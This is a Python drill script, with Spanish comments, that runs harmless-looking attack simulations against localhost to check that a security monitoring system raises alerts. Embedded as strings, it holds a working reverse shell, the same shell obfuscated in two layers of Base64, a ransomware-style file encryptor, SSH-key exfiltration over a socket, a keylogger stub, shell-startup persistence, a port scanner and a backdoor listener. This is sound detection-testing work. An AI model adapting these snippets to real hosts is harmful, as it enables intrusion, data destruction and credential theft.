"""Simulacro: ejecuta scripts de Python que PARECEN peligrosos y comprueba que el SOC los detecte.

Son inofensivos: solo se conectan a 127.0.0.1, escriben dentro de una carpeta temporal que después se borra, y los tokens son inventados.
Con el SOC en marcha:  python3 tools/simulacro.py          (todos)
                       python3 tools/simulacro.py consola  (los que contengan esa palabra)
                       python3 tools/simulacro.py --dejar  (no cerrar sus alertas, para practicar)
"""
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request

SOC = os.environ.get("SOC_URL", "http://127.0.0.1:8900")
TOKEN = "ghp_" + "SIMULACRO0" * 4

# nombre: (qué hace, reglas que se esperan, código). {puerto} es un servicio local del propio simulacro.
CASES = {
    "consola_inversa.py": ("Abre una consola controlada desde la red", {"PY-001", "PY-021"}, """
import os, socket, subprocess
s = socket.create_connection(("127.0.0.1", {puerto}))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
subprocess.call(["/bin/sh"])
"""),
    "oculto.py": ("Esconde una consola inversa en dos capas de Base64", {"PY-001"}, None),
    "secuestro_de_archivos.py": ("Cifra los archivos de una carpeta de prueba", {"PY-007"}, """
import os, time
base = os.path.join({carpeta!r}, "documentos")
for raiz, _, nombres in os.walk(base):
    for n in nombres:
        ruta = os.path.join(raiz, n)
        datos = open(ruta, "rb").read()
        with open(ruta + ".bloqueado", "wb") as f:
            f.write(bytes(b ^ 42 for b in datos))
        os.remove(ruta)
time.sleep(3)
"""),
    "roba_claves.py": ("Lee una clave SSH de mentira y la envía a esta misma máquina", {"PY-005"}, """
import os, socket, time
TOKEN = "{token}"
ruta = os.path.join({carpeta!r}, ".ssh/id_rsa")
s = socket.create_connection(("127.0.0.1", {puerto}))
s.sendall(open(ruta, "rb").read() + TOKEN.encode())
time.sleep(3)
"""),
    "teclado.py": ("Código de un registrador de teclas, que nunca llega a activarse", {"PY-008"}, """
import time
def activar():
    from pynput import keyboard
    with keyboard.Listener(on_press=print) as l:
        l.join()
time.sleep(3)
"""),
    "arranque.py": ("Se agrega a un .bashrc de mentira", {"PY-010"}, """
import os, time
with open(os.path.join({carpeta!r}, ".bashrc"), "a") as f:
    f.write("# simulacro\\n")
time.sleep(3)
"""),
    "escaner.py": ("Prueba puertos de esta misma máquina", {"PY-012"}, """
import socket, time
for p in range(20, 60):
    s = socket.socket()
    s.settimeout(.05)
    s.connect_ex(("127.0.0.1", p))
    s.close()
time.sleep(3)
"""),
    "puerta_trasera.py": ("Escucha en el puerto 4444, solo para esta máquina", {"RED-041"}, """
import socket, time
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.1", 4444))
s.listen()
time.sleep(6)
"""),
    "se_borra.py": ("Borra su propio archivo apenas arranca", {"PY-018"}, """
import os, time
os.remove(__file__)
time.sleep(3)
"""),
    "tarea_normal.py": ("Un script común: no tiene que generar alertas", set(), """
import json, time
print(json.dumps(dict(total=sum(range(100)))))
time.sleep(3)
"""),
}


def api(path, body=None):
    with urllib.request.build_opener(urllib.request.ProxyHandler({})).open(urllib.request.Request(SOC + path, body and json.dumps(body).encode(), {"X-SOC": "1"}), timeout=10) as r:
        return json.load(r)


def listener():
    """Hace de «atacante»: manda un saludo y cierra la consola."""
    server = socket.create_server(("127.0.0.1", 0))

    def serve():
        while True:
            conn, _ = server.accept()
            threading.Thread(target=talk, args=(conn,), daemon=True).start()

    def talk(conn):
        with conn:
            conn.sendall(b"echo simulacro; sleep 5; exit\n")
            time.sleep(6)
    threading.Thread(target=serve, daemon=True).start()
    return server.getsockname()[1]


def hidden(code):
    import base64
    for _ in range(2):
        code = f"import base64\nexec(base64.b64decode({base64.b64encode(code.encode()).decode()!r}))\n"
    return code


def main():
    if os.name == "nt":
        print("El simulacro se ejecuta en Linux, WSL o macOS.")
        return 1
    try:
        before = {a["id"]: a["count"] for a in api("/api/state")["alerts"]}
    except (OSError, urllib.error.URLError):
        print(f"No encuentro el SOC en {SOC}. Abrilo primero, sin --clave.")
        return 1
    words = [w for w in sys.argv[1:] if w != "--dejar"]
    chosen = {n: c for n, c in CASES.items() if not words or any(w in n for w in words)}
    folder, port, failed = tempfile.mkdtemp(prefix="simulacro-", dir=os.path.expanduser("~")), 0, 0
    try:
        os.makedirs(f"{folder}/.ssh")
        os.makedirs(f"{folder}/documentos")
        for name in (".ssh/id_rsa", "documentos/foto.jpg", "documentos/tesis.docx"):
            with open(f"{folder}/{name}", "w") as f:
                f.write("archivo de prueba del simulacro\n")
        running, ports = [], set()
        for name, (what, _, code) in chosen.items():
            port = listener()  # uno por script: el SOC agrupa las consolas que van al mismo destino
            ports.add(port)
            source = code or hidden(CASES["consola_inversa.py"][2].format(puerto=port))
            path = f"{folder}/{name}"
            with open(path, "w") as f:
                f.write(source.format(puerto=port, carpeta=folder, token=TOKEN) if code else source)
            print(f"▶ {name}: {what}")
            running.append(subprocess.Popen([sys.executable, path], cwd=folder, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))
            time.sleep(1.5)
        for p in running:
            try:
                p.wait(15)
            except subprocess.TimeoutExpired:
                p.kill()
        time.sleep(3)
        after = api("/api/state")["alerts"]
        new = [a for a in after if a["count"] > before.get(a["id"], 0)
               and not json.loads(a["evidence"] or "{}").get("Script", "").endswith("simulacro.py")]  # este archivo contiene los ejemplos y también llama la atención
        print(f"\n{'Script':<28}{'Resultado':<14}Alertas")
        for name, (_, want, _) in chosen.items():
            got = {a["rule"]: a for a in new if name in a["evidence"]}
            ok = want <= set(got) if want else not got
            failed += not ok
            shown = ", ".join(f"{k} (nivel {a['level']})" for k, a in sorted(got.items())) or "ninguna"
            print(f"{name:<28}{('✓ detectado' if want else '✓ pasó') if ok else '✗ FALLÓ':<14}{shown}")
    finally:
        shutil.rmtree(folder, ignore_errors=True)
    # Se cierran solas, para que no parezcan ataques de verdad: solo las que nombran la carpeta al azar de esta vez o sus puertos
    mine = [a for a in after if a["count"] > before.get(a["id"], 0) if folder in (a["evidence"] or "") or json.loads(a["evidence"] or "{}").get("Script") == os.path.abspath(__file__) or a["rule"] == "PY-021" and json.loads(a["evidence"]).get("RemotePort") in {str(p) for p in ports}]
    if "--dejar" not in sys.argv:
        for a in mine:
            if a["status"] in ("nueva", "en_curso"):
                api("/api/alert", {"id": a["id"], "status": "cerrada", "note": "Simulacro de TollWatch, no fue un ataque."})
        print(f"\nSe cerraron {len(mine)} alertas del simulacro. Siguen en el SOC, en «cerradas». Con --dejar quedan abiertas para practicar.")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
